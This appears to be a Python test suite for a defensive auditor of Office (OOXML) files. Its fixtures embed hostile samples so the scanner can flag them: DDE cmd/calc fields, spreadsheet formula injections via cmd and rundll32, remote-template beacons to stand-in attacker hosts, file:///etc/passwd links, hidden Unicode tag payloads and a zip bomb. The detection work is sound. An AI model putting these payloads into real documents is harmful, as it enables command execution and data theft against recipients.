import io
import json
import pathlib
import sys
import tempfile
import unittest
import zipfile
from contextlib import redirect_stdout

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))

from sophon_pdf_audit import audit_ooxml_bytes
from sophon_pdf_audit.ooxml import main as ooxml_main


def _make_zip(entries: list[tuple[str, bytes | str]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def _minimal_docx(body: str, extra: list[tuple[str, bytes | str]] | None = None) -> bytes:
    entries: list[tuple[str, bytes | str]] = [
        ("[Content_Types].xml", "<Types/>"),
        ("_rels/.rels", "<Relationships/>"),
        ("word/document.xml", f"<w:document><w:body>{body}</w:body></w:document>"),
    ]
    if extra:
        entries.extend(extra)
    return _make_zip(entries)


class TestSophonOoxmlAuditPython(unittest.TestCase):
    def test_clean_docx_and_disabled_vanish(self):
        data = _minimal_docx('<w:p><w:r><w:rPr><w:vanish w:val="0"/></w:rPr><w:t>Hello</w:t></w:r></w:p>')
        rep = audit_ooxml_bytes(data)
        self.assertEqual(rep["format"], "docx")
        self.assertEqual(rep["risk_level"], "clean")

    def test_tracked_del_split_dde_xxe_beacon_and_unicode_tag(self):
        del_doc = _minimal_docx("<w:p><w:del><w:r><w:delText>SECRET-PY-CANARY</w:delText></w:r></w:del></w:p>")
        rep = audit_ooxml_bytes(del_doc, canary="SECRET-PY-CANARY")
        self.assertEqual(rep["risk_level"], "high")
        self.assertTrue(rep["signals"]["canary_found_in_ooxml"])

        split_dde = _minimal_docx(
            '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>'
            "<w:r><w:instrText>DD</w:instrText></w:r>"
            "<w:r><w:instrText>EAUTO cmd.exe</w:instrText></w:r>"
            '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
        )
        self.assertTrue(audit_ooxml_bytes(split_dde)["signals"]["has_dde_or_external_fields"])

        cdata_dde = _minimal_docx("<w:p><w:r><w:instrText><![CDATA[DDEAUTO calc]]></w:instrText></w:r></w:p>")
        self.assertTrue(audit_ooxml_bytes(cdata_dde)["signals"]["has_dde_or_external_fields"])

        beacon = _minimal_docx(
            "<w:p/>",
            [
                (
                    "word/_rels/settings.xml.rels",
                    '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.test/t.dotm" TargetMode="External"/></Relationships>',
                )
            ],
        )
        self.assertEqual(audit_ooxml_bytes(beacon)["risk_level"], "high")
        self.assertEqual(len(audit_ooxml_bytes(beacon)["signals"]["external_beacon_targets"]), 1)

        tag_chars = "".join(chr(0xE0000 + ord(c)) for c in "EXFIL")
        uni_doc = _minimal_docx(f"<w:p><w:r><w:t>Ok{tag_chars}\u202efdp.exe</w:t></w:r></w:p>")
        uni_rep = audit_ooxml_bytes(uni_doc)
        self.assertEqual(uni_rep["risk_level"], "high")
        self.assertEqual(uni_rep["signals"]["decoded_unicode_tag_payload"], "EXFIL")
        self.assertEqual(uni_rep["signals"]["invisible_unicode_counts"]["bidi_control"], 1)

    def test_xlsx_very_hidden_and_pptx_speaker_notes_and_zip_bomb(self):
        xlsx = _make_zip(
            [
                ("[Content_Types].xml", "<Types/>"),
                ("_rels/.rels", "<Relationships/>"),
                ("xl/workbook.xml", '<workbook><sheets><sheet name="H" sheetId="1" state="veryHidden"/></sheets></workbook>'),
                ("xl/worksheets/sheet1.xml", '<worksheet><sheetData><row><c><f>WEBSERVICE("https://x.test")</f><v>#DIV/0!</v></c></row></sheetData></worksheet>'),
            ]
        )
        xr = audit_ooxml_bytes(xlsx)
        self.assertEqual(xr["format"], "xlsx")
        self.assertEqual(xr["risk_level"], "high")
        self.assertEqual(xr["signals"]["very_hidden_sheets_count"], 1)
        self.assertEqual(xr["signals"]["formula_error_count"], 1)

        bomb = _make_zip(
            [
                ("[Content_Types].xml", "<Types/>"),
                ("_rels/.rels", "<Relationships/>"),
                ("word/document.xml", b"A" * (6 * 1024 * 1024)),
            ]
        )
        br = audit_ooxml_bytes(bomb)
        self.assertTrue(br["signals"]["zip_bomb_or_cap_exceeded"])
        self.assertEqual(br["risk_level"], "medium")

    def test_cli_exit_codes(self):
        with tempfile.TemporaryDirectory() as td:
            clean_p = pathlib.Path(td) / "clean.docx"
            leaky_p = pathlib.Path(td) / "leaky.docx"
            clean_p.write_bytes(_minimal_docx("<w:p><w:r><w:t>Clean</w:t></w:r></w:p>"))
            leaky_p.write_bytes(_minimal_docx("<w:p><w:del><w:r><w:delText>LEAK</w:delText></w:r></w:del></w:p>"))
            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(ooxml_main(["--json", "--fail-on", "high", str(clean_p)]), 0)
            buf2 = io.StringIO()
            with redirect_stdout(buf2):
                self.assertEqual(ooxml_main(["--json", "--fail-on", "high", str(leaky_p)]), 1)
            self.assertEqual(json.loads(buf2.getvalue())["failed_count"], 1)

    def test_round1_qa_bypasses_and_unclosed_comment_recovery(self):
        ws_uri = _minimal_docx(
            "<w:p/>",
            [
                (
                    "word/_rels/document.xml.rels",
                    '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target=" file:///etc/passwd" TargetMode="External"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="//attacker.example/share/a.docx" TargetMode="External"/></Relationships>',
                )
            ],
        )
        rep = audit_ooxml_bytes(ws_uri)
        self.assertEqual(rep["risk_level"], "high")
        self.assertEqual(len(rep["signals"]["external_beacon_targets"]), 2)

        for formula in ("+cmd|'/C calc'!A0", "-cmd|'/C calc'!A0", "@cmd|'/C calc'!A0", "=1+cmd|'/C calc'!A0"):
            xb = _make_zip(
                [
                    ("[Content_Types].xml", "<Types/>"),
                    ("_rels/.rels", "<Relationships/>"),
                    ("xl/workbook.xml", "<workbook/>"),
                    ("xl/worksheets/sheet1.xml", f"<worksheet><sheetData><row><c><f>{formula}</f></c></row></sheetData></worksheet>"),
                ]
            )
            self.assertEqual(audit_ooxml_bytes(xb)["risk_level"], "high")

        masked = _minimal_docx("<!-- unclosed <w:p><w:del><w:r><w:delText>MASKED</w:delText></w:r></w:del></w:p>")
        mrep = audit_ooxml_bytes(masked, canary="MASKED")
        self.assertEqual(mrep["risk_level"], "high")
        self.assertGreaterEqual(mrep["signals"]["tracked_deletions_count"], 1)
        self.assertGreaterEqual(mrep["signals"]["uninspected_entries"], 1)

    def test_round2_qa_utf16_attvalue_gt_subpath_dde_and_uri_bypasses(self):
        u16le = b"\xff\xfe" + "<w:document><w:body><w:p><w:del><w:r><w:delText>U16SECRET</w:delText></w:r></w:del></w:p></w:body></w:document>".encode("utf-16-le")
        u16be_rel = b"\xfe\xff" + '<Relationships><Relationship Id="r>1" Type=".../attachedTemplate" Target="https://evil.test/t.dotm" TargetMode="External"/></Relationships>'.encode("utf-16-be")
        z = _make_zip([("[Content_Types].xml", "<Types/>"), ("_rels/.rels", "<Relationships/>"), ("word/document.xml", u16le), ("word/_rels/document.xml.rels", u16be_rel)])
        rep = audit_ooxml_bytes(z, canary="U16SECRET")
        self.assertEqual(rep["risk_level"], "high")
        self.assertTrue(rep["signals"]["canary_found_in_ooxml"])
        self.assertEqual(len(rep["signals"]["external_beacon_targets"]), 1)

        sub_xlsx = _make_zip([
            ("[Content_Types].xml", "<Types/>"),
            ("_rels/.rels", "<Relationships/>"),
            ("xl/workbook.xml", '<workbook><sheets><sheet name="a>b" sheetId="1" state="veryHidden"/></sheets></workbook>'),
            ("xl/worksheets/sub/sheet1.xml", """<worksheet><sheetData><row><c><f>=1*cmd|'/C calc'!A0</f></c><c><f>=rundll32|'url.dll,OpenURL calc'!A0</f></c></row></sheetData></worksheet>"""),
        ])
        xrep = audit_ooxml_bytes(sub_xlsx)
        self.assertEqual(xrep["risk_level"], "high")
        self.assertEqual(xrep["signals"]["very_hidden_sheets_count"], 1)
        self.assertEqual(len(xrep["signals"]["dde_or_external_fields"]), 2)

        uri_z = _minimal_docx(
            "<w:p/>",
            [("word/_rels/document.xml.rels", '<Relationships><Relationship Id="r1" Type=".../hyperlink" Target="data:text/html,hi" TargetMode="External"/><Relationship Id="r2" Type=".../hyperlink" Target="\u00a0file:///etc/passwd" TargetMode="External"/><Relationship Id="r3" Type=".../hyperlink" Target="/\\attacker.example/share/a.docx" TargetMode="External"/></Relationships>')],
        )
        urep = audit_ooxml_bytes(uri_z)
        self.assertEqual(urep["risk_level"], "high")
        self.assertEqual(len(urep["signals"]["external_beacon_targets"]), 3)

        import time
        fld_flood = _make_zip([
            ("[Content_Types].xml", "<Types/>"),
            ("_rels/.rels", "<Relationships/>"),
            ("ppt/presentation.xml", "<p:presentation/>"),
            ("ppt/notesSlides/notesSlide1.xml", "<p:notes>" + '<p:fld type="slidenum" a="x' * 5000),
        ])
        vanish_flood = _minimal_docx(
            '<w:vanish a="x' * 5000,
            [("word/_rels/document.xml.rels", "<Relationships>" + '<Relationship a="x' * 5000)],
        )
        t0 = time.perf_counter()
        audit_ooxml_bytes(fld_flood)
        audit_ooxml_bytes(vanish_flood)
        self.assertLess(time.perf_counter() - t0, 0.5)

    def test_wave37_python_ooxml_sarif_210_summary_and_node_parity(self):
        import json as _json
        import pathlib as _pl
        import subprocess as _sp
        import tempfile as _tf
        from sophon_pdf_audit import ooxml as _ooxml

        repo_root = _pl.Path(__file__).resolve().parents[2]
        leaky_bytes = _minimal_docx(
            "<w:p><w:del><w:r><w:delText>CANARY-OOXML-99</w:delText></w:r></w:del></w:p>",
            [
                ("word/comments.xml", "<w:comments><w:comment w:id='1'><w:p><w:r><w:t>internal note</w:t></w:r></w:p></w:comment></w:comments>"),
                ("docProps/core.xml", "<cp:coreProperties xmlns:dc='http://purl.org/dc/elements/1.1/'><dc:creator>Alice Internal</dc:creator></cp:coreProperties>"),
                (
                    "word/_rels/document.xml.rels",
                    '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm?secret=abc" TargetMode="External"/></Relationships>',
                ),
            ],
        )

        with _tf.TemporaryDirectory() as tmp:
            td = _pl.Path(tmp)
            leaky = td / "board memo.docx"
            leaky.write_bytes(leaky_bytes)
            empty_dir = td / "empty"
            empty_dir.mkdir()

            py_sarif = td / "py.sarif"
            py_summary = td / "summary.md"
            rc = _ooxml.main([
                "--canary", "CANARY-OOXML-99",
                "--sarif", str(py_sarif),
                "--summary-file", str(py_summary),
                str(leaky),
            ])
            self.assertEqual(rc, 1)
            sarif = _json.loads(py_sarif.read_text(encoding="utf-8"))
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertEqual(sarif["$schema"], "https://json.schemastore.org/sarif-2.1.0.json")
            driver = sarif["runs"][0]["tool"]["driver"]
            self.assertEqual(driver["name"], "sophon-ooxml-audit")
            self.assertEqual([r["id"] for r in driver["rules"]], [f"SOPHON-OOXML-00{i}" for i in range(1, 7)])
            py_rule_ids = sorted(res["ruleId"] for res in sarif["runs"][0]["results"])
            self.assertEqual(py_rule_ids, ["SOPHON-OOXML-002", "SOPHON-OOXML-004", "SOPHON-OOXML-005", "SOPHON-OOXML-006"])
            # Beacon URL query string must be redacted in SARIF message
            beacon_msgs = [r["message"]["text"] for r in sarif["runs"][0]["results"] if r["ruleId"] == "SOPHON-OOXML-002"]
            self.assertTrue(beacon_msgs and "secret=abc" not in beacon_msgs[0] and "https://evil.example" in beacon_msgs[0])
            self.assertIn("board%20memo.docx", sarif["runs"][0]["results"][0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"])
            self.assertIn("### Sophon OOXML Security & Outbound Leak Audit", py_summary.read_text(encoding="utf-8"))

            # Cross-engine parity with Node CLI on identical DOCX bytes
            node_sarif = td / "node.sarif"
            nres = _sp.run(
                ["node", str(repo_root / "bin" / "audit-ooxml.mjs"), "--canary", "CANARY-OOXML-99", "--sarif", str(node_sarif), str(leaky)],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(nres.returncode, 1)
            node_doc = _json.loads(node_sarif.read_text(encoding="utf-8"))
            node_rule_ids = sorted(res["ruleId"] for res in node_doc["runs"][0]["results"])
            self.assertEqual(py_rule_ids, node_rule_ids)

            # --allow-empty writes valid empty SARIF 2.1.0 and exits 0
            empty_sarif = td / "empty.sarif"
            self.assertEqual(_ooxml.main(["--allow-empty", "--sarif", str(empty_sarif), str(empty_dir)]), 0)
            self.assertEqual(_json.loads(empty_sarif.read_text(encoding="utf-8"))["runs"][0]["results"], [])

            # Fail closed on CR/LF, NUL bytes, empty --sarif, abbreviated flags, and combined -h; accept case-insensitive --fail-on
            self.assertEqual(_ooxml.main(["--sarif", "bad\npath.sarif", str(leaky)]), 2)
            self.assertEqual(_ooxml.main(["--summary-file", "bad\rpath.md", str(leaky)]), 2)
            self.assertEqual(_ooxml.main(["--sarif", "bad\x00path.sarif", str(leaky)]), 2)
            self.assertEqual(_ooxml.main(["--summary-file", "bad\x00path.md", str(leaky)]), 2)
            self.assertEqual(_ooxml.main(["bad\x00target.docx"]), 2)
            self.assertEqual(_ooxml.main(["--sarif", "", str(leaky)]), 2)
            self.assertEqual(_ooxml.main(["--sar", str(py_sarif), str(leaky)]), 2)
            self.assertEqual(_ooxml.main(["--fail-on", "HIGH", str(leaky)]), 1)
            self.assertEqual(_ooxml.main(["-h", str(leaky)]), 2)
            self.assertEqual(_ooxml.main(["-h"]), 0)


if __name__ == "__main__":
    unittest.main()
